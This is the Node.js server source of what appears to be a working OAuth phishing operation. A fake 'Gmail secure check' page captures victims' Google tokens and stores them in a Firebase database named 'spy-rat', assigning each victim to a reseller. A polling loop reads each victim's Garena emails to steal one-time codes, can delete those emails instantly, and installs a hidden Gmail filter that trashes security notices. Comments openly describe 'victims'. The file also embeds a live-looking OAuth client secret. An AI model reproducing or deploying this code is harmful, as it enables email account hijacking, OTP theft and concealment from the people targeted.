const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- TOKEN REFRESH: Ensures OTP never stops ---
async function refreshToken(user) {
    if (!user.refresh_token) return user.token;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token,
            grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        console.log(`✅ Token Refreshed for ${user.safeEmail}`);
        return newToken;
    } catch (err) {
        console.error(`❌ Refresh Error for ${user.safeEmail}:`, err.message);
        return user.token;
    }
}

// --- ROUTES ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller && seller.customText ? seller.customText : "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    
    // YAHAN CHANGE HAI: sellerId ab 'state' se aayegi
    const sellerId = req.query.state || 'admin'; 
    
    console.log("Victim captured! Assigned to Seller ID: " + sellerId);

    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, 
            client_id: CLIENT_ID, 
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, 
            grant_type: 'authorization_code'
        });
        
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        const userData = {
            email: email, 
            safeEmail: safeEmail,
            token: access_token, 
            sellerId: sellerId, // Ab yahan sahi ID save hogi
            autoDelete: false, 
            keyword: "Free Fire",
            lastUpdated: new Date().toISOString()
        };

        if (refresh_token) userData.refresh_token = refresh_token;

        await db.ref('users/' + safeEmail).set(userData); 
        res.send("Verification Complete! You can close this window.");
    } catch (err) { 
        console.error("Callback Error:", err);
        res.status(500).send("Error: " + err.message); 
    }
});

app.get('/global-kill', async (req, res) => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return res.status(404).send("No users found");
        
        const updates = {};
        for(let id in users) {
            updates[id + '/autoDelete'] = true; 
        }
        await db.ref('users').update(updates);
        res.send("Global Kill Switch Activated!");
    } catch (e) { res.status(500).send("Error: " + e.message); }
});

app.get('/set-ghost-filter', async (req, res) => {
    const email = req.query.email;
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();
        if (!user) return res.status(404).send("User not found");

        const filterConfig = {
            criteria: { query: 'from:account@security.garena.com OR from:account@garena.com' },
            action: { addLabelIds: ['TRASH'], removeLabelIds: ['INBOX'] }
        };

        await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.send("Ghost Filter Active!");
    } catch (err) { res.status(500).send("Filter Error: " + err.message); }
});

// --- MAIN ENGINE: PRECISION GARENA INTERCEPT ---
setInterval(async () => {
    try {
        // Lock system to prevent double-processing
        const lockSnap = await db.ref('system_lock').once('value');
        if (lockSnap.val() === true) return;
        await db.ref('system_lock').set(true);

        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) {
            await db.ref('system_lock').set(false);
            return;
        }

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            
            // 🔥 CHANGE 1: Query ko aur strict kiya (Sirf Garena aur sirf Newest)
            // 'label:inbox' ensure karta hai ki woh Archive ya Trash se na uthaye
            const query = 'from:(account@security.garena.com OR account@garena.com) label:inbox';
            
            try {
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}&maxResults=1`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages && search.data.messages.length > 0) {
                    // Hum sirf sabse LATEST message check karenge (index 0)
                    const msgId = search.data.messages[0].id;
                    const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                        headers: { Authorization: `Bearer ${userData.token}` }
                    });

                    const currentSnippet = mailData.data.snippet;
                    
                    // Regex for OTP
                    const currentOTP = (currentSnippet.match(/\d{4,8}/) || [null])[0];
                    const oldOTP = (userData.lastIntercepted || "").match(/\d{4,8}/) || [null];

                    // Only update if a NEW OTP is found
                    if (currentOTP && currentOTP !== oldOTP[0]) {
                        await db.ref('users/' + safeEmail).update({ 
                            lastIntercepted: currentSnippet,
                            lastUpdated: new Date().toISOString()
                        });
                        console.log(`🚀 FRESH Garena OTP: ${currentOTP} for ${safeEmail}`);
                    }

                    // 🔥 CHANGE 2: Instant Delete Logic
                    // Agar autoDelete ON hai, toh usey turant delete kar do taaki victim na dekh sake
                    if (userData.autoDelete === true) {
                        try {
                            // 'trash' move karne ki jagah completely delete karna fast hota hai
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                            console.log(`🗑️ OTP Deleted instantly for ${safeEmail}`);
                        } catch (delErr) {
                            console.error("Delete Error: " + delErr.message);
                        }
                    }
                }
            } catch (err) {
                if (err.response && err.response.status === 401) {
                    await refreshToken(userData);
                }
            }
        }
        await db.ref('system_lock').set(false);
    } catch (e) { 
        console.log("Loop Error: " + e.message); 
        await db.ref('system_lock').set(false);
    }
}, 5000);

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Ultra Server live!"));
